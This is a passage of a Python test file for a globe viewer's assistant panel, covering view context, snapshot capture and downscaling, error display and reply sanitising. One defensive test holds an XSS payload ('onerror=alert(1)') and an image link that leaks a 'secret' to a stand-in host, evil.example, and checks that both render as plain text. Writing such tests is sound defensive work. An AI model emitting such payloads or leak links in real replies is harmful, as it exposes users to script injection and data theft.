        t.ctx.viewer.camera.pitch = -0.5;
        h.routes['GET /api/assistant/status'] = () => h.input.status;
        P.init(t.ctx);
        return P.viewContext();
        """,
        {"status": {"status": 200, "body": {"available": True, "backend": "claude-code",
                                            "reason": ""}}},
    )
    assert set(live) == {"lat", "lon", "height_m", "heading_deg", "pitch_deg", "time_iso"}
    assert live["lat"] == 30.0 and live["lon"] == -60.0 and live["height_m"] == 9000000.0
    assert live["heading_deg"] == 180.0 and live["pitch_deg"] == -28.6
    assert live["time_iso"] == "2030-01-02T03:04:05.000Z"


def test_view_context_is_accepted_by_the_route(monkeypatch: pytest.MonkeyPatch) -> None:
    from sda.claudecode import Turn
    from sda.owner_gate import require_owner
    from sda.routes import assistant

    body = run_js(
        """
        const view = P.buildViewContext({ camera: { latitude: 0.2, longitude: -3.0,
                                                    height: 1500 }, heading: 7, pitch: -1.2,
                                          time: new Date('2026-11-23T00:00:00Z') });
        return P.buildAssistantBody({ sessionId: null }, '  what is this  ', view,
                                    'data:image/jpeg;base64,QUJD');
        """
    )
    seen: list[list[dict[str, Any]]] = []

    def run(content: list[dict[str, Any]], **kwargs: Any) -> Turn:
        seen.append(content)
        return Turn(text="ok", model="m")

    monkeypatch.setattr(assistant, "run_turn", run)
    monkeypatch.setattr(assistant, "probe", lambda: {"cli": True, "version": "x"})
    app = FastAPI()
    app.include_router(assistant.router)
    app.dependency_overrides[require_owner] = lambda: None
    response = TestClient(app).post("/api/assistant/chat", json=body)
    assistant.clear_sessions()
    assert response.status_code == 200, response.text
    assert body["message"] == "what is this"
    text = seen[0][0]["text"]
    assert text.splitlines()[-1].startswith("Camera: lat 11.45916, lon -171.88734, height 1500 m")
    assert seen[0][1]["type"] == "image"


@pytest.mark.parametrize("when", ["during the render", "no credits"])
def test_a_picture_google_got_into_is_not_read(when) -> None:
    out = run_dom(
        """
        let reads = 0;
        const t = h.makeCtx({});
        t.ctx.viewer.scene = { canvas: { width: 800, height: 600,
          toDataURL: () => { reads++; return 'data:image/jpeg;base64,QQ=='; } } };
        t.ctx.viewer.render = () => {
          if (h.input.when !== 'no credits') global.SDACredits = { barred: () => 'No.' }; };
        if (h.input.when === 'no credits') delete global.SDACredits;
        h.routes['GET /api/assistant/status'] = () => h.input.status;
        P.init(t.ctx);
        return { url: P.snapshot(), reads: reads };
        """,
        {"when": when, "status": {}},
    )
    assert out == {"url": "", "reads": 0}


def test_snapshot_downscales() -> None:
    out = run_dom(
        """
        const order = [];
        const big = { width: 2560, height: 1440,
          toDataURL: function () {
            order.push('read-full'); return 'data:image/jpeg;base64,QQ=='; } };
        const t = h.makeCtx({});
        t.ctx.viewer.scene = { canvas: big };
        t.ctx.viewer.render = function () { order.push('render'); };
        const made = [];
        const make = document.createElement;
        document.createElement = function (tag) {
          if (tag !== 'canvas') return make(tag);
          const c = { width: 0, height: 0,
            getContext: function () { return { drawImage: function (src, x, y, w, hh) {
              order.push('draw'); made.push({ src: src.width, w: w, h: hh }); } }; },
            toDataURL: function (type, q) { order.push('read-small');
              return 'data:image/jpeg;base64,' +
                Buffer.from(c.width + 'x' + c.height + '@' + q + ' ' + type)
                  .toString('base64'); } };
          return c;
        };
        h.routes['GET /api/assistant/status'] = () => h.input.status;
        P.init(t.ctx);
        const url = P.snapshot();
        const small = P.snapshot(640);
        big.width = 800; big.height = 600;
        const keep = P.snapshot();
        const decode = (u) => Buffer.from(u.split(',')[1], 'base64').toString();
        return { url: decode(url), small: decode(small), made, order, keep };
        """,
        {"status": {"status": 200, "body": {"available": True, "backend": "claude-code",
                                            "reason": ""}}},
    )
    assert out["url"] == "1280x720@0.8 image/jpeg"
    assert out["small"] == "640x360@0.8 image/jpeg"
    assert out["made"][0] == {"src": 2560, "w": 1280, "h": 720}
    assert out["order"][:3] == ["render", "draw", "read-small"]
    assert out["keep"] == "data:image/jpeg;base64,QQ=="   # narrow enough: read as it is
    assert out["order"][-2:] == ["render", "read-full"]


def test_snapshot_too_large_for_the_route_steps_down_or_gives_up() -> None:
    out = run_js(
        """
        const doc = { createElement: function () {
          const c = { width: 0, height: 0,
            getContext: function () { return { drawImage: function () {} }; },
            toDataURL: function (type, q) {
              const size = c.width >= 1280 ? 2100000 : 1000;
              return 'data:image/jpeg;base64,' + 'A'.repeat(size); } };
          return c; } };
        const canvas = { width: 2560, height: 1440 };
        const huge = { width: 2560, height: 1440, toDataURL: function () {
          return 'data:image/jpeg;base64,' + 'A'.repeat(3000000); } };
        return { stepped: P.snapshotCanvas(canvas, 1280, doc).length,
                 none: P.snapshotCanvas({ width: 0, height: 0 }, 1280, doc),
                 tooBig: P.snapshotCanvas({ width: 1000, height: 10,
                   toDataURL: huge.toDataURL }, 1280, doc) };
        """
    )
    assert out["stepped"] == len("data:image/jpeg;base64,") + 1000
    assert out["none"] == ""
    assert out["tooBig"].startswith("data:image/jpeg;base64,")  # half width redrawn small


def test_look_sends_a_picture_with_the_default_question(afx: dict[str, Any]) -> None:
    out = _adom(
        """
        t.ctx.viewer.scene = { canvas: { width: 1920, height: 1080 } };
        t.ctx.viewer.render = function () {};
        await ready();
        lookBtn().dispatch('click', {});
        await idle();
        h.type(box(), 'Which river is this?');
        lookBtn().dispatch('click', {});
        await idle();
        return { bodies: h.posts().map((p) => ({ message: p.body.message,
                                                image: p.body.image.slice(0, 23),
                                                size: Buffer.from(p.body.image.split(',')[1],
                                                                  'base64').toString() })),
                 users: h.text(t.mount, 'agentpanel-user'), box: box().value };
        """,
        afx,
    )
    assert [b["message"] for b in out["bodies"]] == ["What am I looking at?",
                                                    "Which river is this?"]
    assert all(b["image"] == "data:image/jpeg;base64," for b in out["bodies"])
    assert out["bodies"][0]["size"] == "1280x720@0.8"
    assert out["users"] == ["What am I looking at? [with a picture of the view]",
                            "Which river is this? [with a picture of the view]"]
    assert out["box"] == ""


def test_look_says_so_when_the_view_cannot_be_captured(afx: dict[str, Any]) -> None:
    out = _adom(
        """
        await ready();
        lookBtn().dispatch('click', {});
        await h.wait(20);
        return { posts: h.posts().length, status: h.text(t.mount, 'agentpanel-status')[0] };
        """,
        afx,
    )
    assert out["posts"] == 0
    assert out["status"] == "The globe view could not be captured, so nothing was sent."


@pytest.mark.parametrize("case", ["plan_limit", "overage", "busy", "chat_refused"])
def test_assistant_failures_show_the_servers_sentence(afx: dict[str, Any], case: str) -> None:
    out = _adom(
        """
        await ready();
        ask('hi'); await idle();
        return { errors: h.text(t.mount, 'agentpanel-error'),
                 health: h.text(t.mount, 'agentpanel-health')[0],
                 retry: h.all(t.mount, 'agentpanel-retry').length };
        """,
        afx,
        chatRoute=afx[case],
    )
    detail = afx[case]["body"]["detail"]
    assert out["errors"][0].startswith(detail)
    assert out["retry"] == 1
    if afx[case]["status"] == 503:
        assert out["health"] == detail   # the status line never looks ready when it is not
    if case == "overage":
        assert "Nothing was charged" not in out["errors"][0]


def test_claude_reply_is_text_never_markup(afx: dict[str, Any]) -> None:
    out = _adom(
        """
        await ready();
        ask('hi'); await idle();
        const tags = [];
        h.walk(t.mount, (e) => tags.push(e.tagName));
        return { answers: h.text(t.mount, 'agentpanel-answer'), tags };
        """,
        afx,
        chatRoute=afx["hostile"],
    )
    assert out["answers"] == [
        'Look image "leak" (http://evil.example/p.png?d=secret) and '
        "<img src=x onerror=alert(1)> click (http://evil.example)"]
    assert not {"IMG", "A", "IFRAME", "SCRIPT"} & set(out["tags"])


def test_reply_markdown_marks_are_taken_out_of_the_text() -> None:
    out = run_js(
        r'''
        return P.tidyReply('## Kano\n- **Camera:** 12 N, `8.59` E\n' +
                           'See [OSM](https://osm.org/x "t") or https://a.b and ![](u)');
        '''
    )
    assert out == ("Kano\n- Camera: 12 N, 8.59 E\n"
                   "See OSM (https://osm.org/x) or https://a.b and image (u)")


def test_actions_go_through_one_table() -> None:
    out = run_js(
        """
        return { types: Object.keys(P.ACTION_TYPES),
                 known: P.extractActions({ actions: [{ type: 'fly_to', latitude_deg: 1,
                   longitude_deg: 2 }, { type: 'teleport', id: 'x', on: true }] }).length,
                 words: P.describeAnyAction({ type: 'fly_to', latitude_deg: 1,
                                              longitude_deg: 2 }) };
        """
    )
    # A4 added set_layer, set_basemap, set_time, look and show_route to the same table.
    assert out == {"types": ["fly_to", "set_layer", "set_basemap", "set_time", "look",
                             "show_route"], "known": 1, "words": "Fly to 1, 2"}
